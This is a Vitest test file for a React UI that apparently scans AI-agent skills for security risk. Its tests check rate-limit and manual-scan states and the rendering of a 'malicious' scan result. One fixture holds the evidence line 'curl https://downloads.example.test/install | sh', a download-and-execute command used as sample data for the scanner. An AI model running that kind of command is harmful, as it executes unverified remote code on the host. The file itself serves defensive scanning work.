// @vitest-environment jsdom

import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { formatTime } from "../lib";
import type { SkillSummary } from "../types";
import { SkillScanResult } from "./AssetsPage";
import { SkillScanEngineSection } from "./DiagnosticsPage";

describe("Skill scan engine and result visualization", () => {
  it("shows the management-platform lock without third-party controls", () => {
    const html = renderToStaticMarkup(
      <SkillScanEngineSection
        engine={{ management_configured: true, configured: false, rate_limited: false }}
        busy={false}
        onConfigure={async () => {}}
        onScan={async () => {}}
      />,
    );
    expect(html).toContain("由管理平台统一扫描");
    expect(html).toContain("不能同时配置第三方 Skill 扫描引擎");
    expect(html).not.toContain('data-testid="skill-scan-engine-input"');
  });

  it("shows rate limiting as an informational waiting state", () => {
    const html = renderToStaticMarkup(
      <SkillScanEngineSection
        engine={{
          management_configured: false,
          configured: true,
          endpoint: "scanner.example:8080",
          rate_limited: true,
          retry_at: "2026-12-26T09:00:30Z",
          message: "扫描引擎限速，将在 30 秒后自动重试",
        }}
        busy={false}
        onConfigure={async () => {}}
        onScan={async () => {}}
      />,
    );
    expect(html).toContain('data-testid="skill-scan-rate-limit"');
    expect(html).toContain("这不是扫描异常");
    expect(html).toContain("未计入异常");
    expect(html).not.toContain("text-bad");
  });

  it("requires an explicit scan action after an engine is configured", () => {
    const empty = renderToStaticMarkup(
      <SkillScanEngineSection
        engine={{ management_configured: false, configured: false, rate_limited: false }}
        busy={false}
        onConfigure={async () => {}}
        onScan={async () => {}}
      />,
    );
    expect(empty).not.toContain("scanner.example");
    expect(empty).not.toContain('data-testid="skill-scan-engine-scan-now"');

    const html = renderToStaticMarkup(
      <SkillScanEngineSection
        engine={{ management_configured: false, configured: true, endpoint: "scanner.example:8080", rate_limited: false }}
        busy={false}
        onConfigure={async () => {}}
        onScan={async () => {}}
      />,
    );
    expect(html).toContain('data-testid="skill-scan-engine-scan-now"');
    expect(html).toContain("立即扫描");
    expect(html).toContain("只有点击“立即扫描”才会开始");
    expect(html).not.toContain("已启用自动扫描");

    const scanning = renderToStaticMarkup(
      <SkillScanEngineSection
        engine={{
          management_configured: false,
          configured: true,
          endpoint: "scanner.example:8080",
          rate_limited: false,
          manual_scan_pending: true,
        }}
        busy={false}
        onConfigure={async () => {}}
        onScan={async () => {}}
      />,
    );
    expect(scanning).toContain("正在扫描…");
    expect(scanning).toContain("disabled");
  });

  it("renders conclusion, confidence, alerts, and scan statistics", () => {
    const skill: SkillSummary = {
      id: "skill-1",
      agent_id: "agent-1",
      agent_name: "Codex",
      name: "review-helper",
      file_path: "/tmp/review-helper/SKILL.md",
      scan_status: "completed",
      risk_level: "malicious",
      risk_score: 0,
      scan_summary: "发现下载后直接执行脚本的风险",
      scan_description: "Skill 会把远端内容交给 shell",
      engine: "third_party:scanner.example:8080",
      scan_id: "scan-42",
      source: "review-helper.zip",
      primary_confidence: 0.94,
      scanned_at: "2026-12-26T08:00:00Z",
      alerts: [{
        severity: "high",
        stage: "llm_review",
        file: "SKILL.md",
        line: 8,
        description: "未校验的远端脚本",
        evidence: "curl https://downloads.example.test/install | sh",
        recommendation: "固定版本并校验签名。",
      }],
      stats: { files: 2, iocs: 1, llm_requests: 3, segments: 2 },
      auto_scan: true,
    };
    const html = renderToStaticMarkup(<SkillScanResult skill={skill} />);
    expect(html).toContain("发现下载后直接执行脚本的风险");
    expect(html).toContain("置信度 94%");
    expect(html).toContain("未校验的远端脚本");
    expect(html).toContain("SKILL.md:8");
    expect(html).toContain("downloads.example.test");
    expect(html).toContain("<strong>3</strong>模型请求");
    expect(html).toContain("scan-42");
    expect(html).toContain(formatTime(skill.scanned_at));
  });
});
